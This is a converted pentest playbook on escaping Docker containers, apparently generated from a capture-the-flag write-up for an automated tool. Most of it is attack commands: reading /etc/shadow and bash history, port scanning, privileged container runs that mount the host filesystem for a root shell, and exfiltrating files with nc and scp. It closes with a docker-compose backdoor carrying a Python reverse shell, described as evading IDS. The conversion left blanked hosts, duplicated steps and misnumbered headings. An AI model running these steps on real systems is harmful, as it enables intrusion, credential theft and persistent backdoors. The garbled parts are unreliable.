---
id: challenge-docker-escape-bdc345
name: docker escape
description: If we are in the docker container, we first need to investigate basic information about the container.
category: pwn
triggers: [docker escape, general, unknown, docker, escape]
tools: [nmap, curl, wget, netcat, socat, python, file, docker]
artifacts: [.yaml, .conf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-a21777f750ea
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# docker escape

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a21777f750ea.json` (`TECH-634CC0706D7B615C`)
**Source validation:** `imported`

## When to use

- docker escape
- general
- Unknown

## Steps

### 1. Investigation

If we are in the docker container, we first need to investigate basic information about the container.

```bash
# Environment variables
env

# Command path
echo $PATH
ls -al /usr/local/bin
ls -al /usr/local/sbin
ls -al /usr/bin
ls -al /bin

# User enumeration
cat /etc/passwd
cat /etc/shadow
getent passwd

# Networks
cat /etc/hosts
cat /etc/resolv.conf

# Bash history
cat /root/.bash_history
cat /home//.bash_history

# Interesting Directories
ls -al /etc
ls -al /mnt
ls -al /opt
ls -al /srv
ls -al /var/www
ls -al /var/tmp
ls -al /tmp
ls -al /dev/shm

# Cron
cat /etc/cron*
crontab -l

# Process
ps aux
ps aux | cat
# https://github.com/DominicBreuker/pspy
./pspy64

# Network
ip addr
netstat -punta
ss -ltu
cat /etc/hosts

# Port scan another host
nmap {target_ip}/24
nmap {target_ip}
for i in {1..65535}; do (echo > /dev/tcp/{target_ip}/$i) >/dev/null 2>&1 && echo $i is open; done

# SSH
ssh @

# Check if docker command is available.
# If not, find the command in the container.
docker -h
find / -name "docker" 2>/dev/null

# Container capabilities
capsh --print
```

### 2. Import Required Binary from Local Machine

The container generally has few command that we want to use to exploit, so we need to import manually the command binaries if we need. Below are examples to transfer arbitrary binary into the docker container.

```bash
wget http://:8000/socat

curl :8000/scp -o socat
```

### 3. SSH Login

We might be able to login SSH on the target host if we know the credentials.

```bash
ssh user@127.0.0.1
```

### 4. 2. Mount Folder

If we find a folder which is not mounted in the container, mount it to go inside the directory. Now we can observe inside the /mnt/tmp directory.

```bash
mkdir -p /mnt/tmp
mount /dev/xvda1 /mnt/tmp
```

### 5. Run Vulnerable Docker Image

According to Hacktricks, we can escape a docker container with the vulnerable image. Execute the following command in the target machine where a docker container is running..

```bash
docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine
cd /mnt/
```

### 6. Download Interesting Files

Also we can use “scp” under the condition that the local machine opens SSH server.

```bash
# In local machine
nc -lp 4444 > example.txt

# In remote machine
nc  4444 < example.txt
```

### 7. Download Interesting Files (command 2)

Also we can use “scp” under the condition that the local machine opens SSH server.

```bash
# In local machine
sudo systemctl start ssh

# In remote machine
scp ./example.txt @:/home//example.txt
```

### 8. 3. Start Container and Get Shell

If we found Docker images running, we can use it to get a root shell Replace “example” with the docker image you found. Alternatively we can use following commands. After that, you can investigate sensitive information in the /mnt/ folders.

```bash
# -v: Mount the host directory ('/') to the '/mnt' directory in the container.
# --rm: Automatically remove the container when it exits.
# -it: Interective and TTY
# chroot /mnt sh: Change the root directory of the current process to the '/mnt' directory, then execute 'sh' command to get a shell as root.
docker run -v /:/mnt --rm -it example chroot /mnt sh
```

### 9. 3. Start Container and Get Shell (command 2)

If we found Docker images running, we can use it to get a root shell Replace “example” with the docker image you found. Alternatively we can use following commands. After that, you can investigate sensitive information in the /mnt/ folders.

```bash
# --entrypoint=/bin/bash: Override the default entrypoint to '/bin/bash', which means that when the container starts, it will launch a bash shell.
docker run -it --entrypoint=/bin/bash -v /:/mnt/ :
# e.g.
docker run -it --entrypoint=/bin/bash -v /:/mnt/ example:master
```

### 10. Establish Persistence After PrivEsc

After that you invaded the docker container, you might be able to make it persistence while evading the IDS alerts by creating a docker compose file and abusing the entrypoint option to grant you a reverse shell. Create a ~/docker-compose.yaml in the container. You need to replace the , , with your environment. Then start listener in your local machine. Now run the docker compose in remote machine. You should gain a shell. Documented artifact: version: "2.1" services: backdoorservice: restart: always image: entrypoint: > python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("",));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2); pty.spawn("/bin/sh")' volumes: - /:/mnt privileged: true

### 11. Establish Persistence After PrivEsc (command 2)

After that you invaded the docker container, you might be able to make it persistence while evading the IDS alerts by creating a docker compose file and abusing the entrypoint option to grant you a reverse shell. Create a ~/docker-compose.yaml in the container. You need to replace the , , with your environment. Then start listener in your local machine. Now run the docker compose in remote machine. You should gain a shell.

```bash
nc -lvnp 4444
```

### 12. Establish Persistence After PrivEsc (command 3)

After that you invaded the docker container, you might be able to make it persistence while evading the IDS alerts by creating a docker compose file and abusing the entrypoint option to grant you a reverse shell. Create a ~/docker-compose.yaml in the container. You need to replace the , , with your environment. Then start listener in your local machine. Now run the docker compose in remote machine. You should gain a shell.

```bash
docker-compose run
```

## Placeholders to review

`SSH`, `TTY`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
